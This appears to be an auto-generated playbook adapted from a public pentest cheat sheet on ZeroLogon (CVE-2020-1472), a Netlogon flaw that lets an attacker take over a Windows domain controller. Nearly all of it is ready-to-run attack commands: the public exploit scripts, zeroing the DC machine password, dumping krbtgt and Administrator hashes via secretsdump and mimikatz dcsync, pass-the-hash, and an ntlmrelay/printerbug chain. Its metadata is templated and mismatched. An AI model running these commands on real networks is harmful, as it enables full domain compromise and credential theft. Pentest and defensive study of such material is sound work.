# ZeroLogon

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E4D68DFC16D9FAA9`
> Repository: swisskyrepo/InternalAllTheThings
> Original path: docs/active-directory/CVE/ZeroLogon.md
> Source: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/CVE/ZeroLogon.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Zerologon:Unauthenticated domain controller compromise by subverting Netlogon cryptography (CVE-2020-1472) - Tom Tervoort - September 15, 2020

## Concept

Zerologon:Unauthenticated domain controller compromise by subverting Netlogon cryptography (CVE-2020-1472) - Tom Tervoort - September 15, 2020

## Objective

Reproduce the documented solution for ZeroLogon and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, git, impacket

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
# Check (https://github.com/SecuraBV/CVE-2020-1472)
proxychains python3 zerologon_tester.py DC01 {target_ip}

git clone https://github.com/dirkjanm/CVE-2020-1472.git

# Activate a virtual env to install impacket
python3 -m venv venv
source venv/bin/activate
pip3 install .

# Exploit the CVE (https://github.com/dirkjanm/CVE-2020-1472/blob/master/cve-2020-1472-exploit.py)
proxychains python3 cve-2020-1472-exploit.py DC01 {target_ip}

# Find the old NT hash of the DC
proxychains secretsdump.py -history -just-dc-user 'DC01$' -hashes :31d6cfe0d16ae931b73c59d7e0c089c0 'CORP/DC01$@DC01.CORP.LOCAL'

# Restore password from secretsdump
# secretsdump will automatically dump the plaintext machine password (hex encoded)
# when dumping the local registry secrets on the newest version
python restorepassword.py CORP/DC01@DC01.CORP.LOCAL -target-ip {target_ip} -hexpass e6ad4c4f64e71cf8c8020aa44bbd70ee711b8dce2adecd7e0d7fd1d76d70a848c987450c5be97b230bd144f3c3
deactivate
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
git clone https://github.com/nccgroup/nccfsas
# Check
execute-assembly SharpZeroLogon.exe win-dc01.vulncorp.local

# Resetting the machine account password
execute-assembly SharpZeroLogon.exe win-dc01.vulncorp.local -reset

# Testing from a non Domain-joined machine
execute-assembly SharpZeroLogon.exe win-dc01.vulncorp.local -patch

# Now reset the password back
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
privilege::debug
# Check for the CVE
lsadump::zerologon /target:DC01.LAB.LOCAL /account:DC01$

# Exploit the CVE and set the computer account's password to ""
lsadump::zerologon /target:DC01.LAB.LOCAL /account:DC01$ /exploit

# Execute dcsync to extract some hashes
lsadump::dcsync /domain:LAB.LOCAL /dc:DC01.LAB.LOCAL /user:krbtgt /authuser:DC01$ /authdomain:LAB /authpassword:"" /authntlm
lsadump::dcsync /domain:LAB.LOCAL /dc:DC01.LAB.LOCAL /user:Administrator /authuser:DC01$ /authdomain:LAB /authpassword:"" /authntlm

# Pass The Hash with the extracted Domain Admin hash
sekurlsa::pth /user:Administrator /domain:LAB /rc4:HASH_NTLM_ADMIN

# Use IP address instead of FQDN to force NTLM with Windows APIs
# Reset password to Waza1234/Waza1234/Waza1234/
# https://github.com/gentilkiwi/mimikatz/blob/6191b5a8ea40bbd856942cbc1e48a86c3c505dd3/mimikatz/modules/kuhl_m_lsadump.c#L2584
lsadump::postzerologon /target:{target_ip} /account:DC01$
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
netexec smb {target_ip} -u username -p password -d domain -M zerologon
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
# Check if one DC is running the PrintSpooler service
rpcdump.py {target_ip} | grep -A 6 "spoolsv"

# Setup ntlmrelay in one shell
ntlmrelayx.py -t dcsync://DC01.LAB.LOCAL -smb2support

#Trigger printerbug in 2nd shell
python3 printerbug.py 'LAB.LOCAL'/joe:Password123@{target_ip} {target_ip}
```

## Source

- Repository: `swisskyrepo/InternalAllTheThings`
- Path: `docs/active-directory/CVE/ZeroLogon.md`
- Commit: `203bb0c0b290bf7c9158c32d43523b8d66f292c1`
- URL: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/CVE/ZeroLogon.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
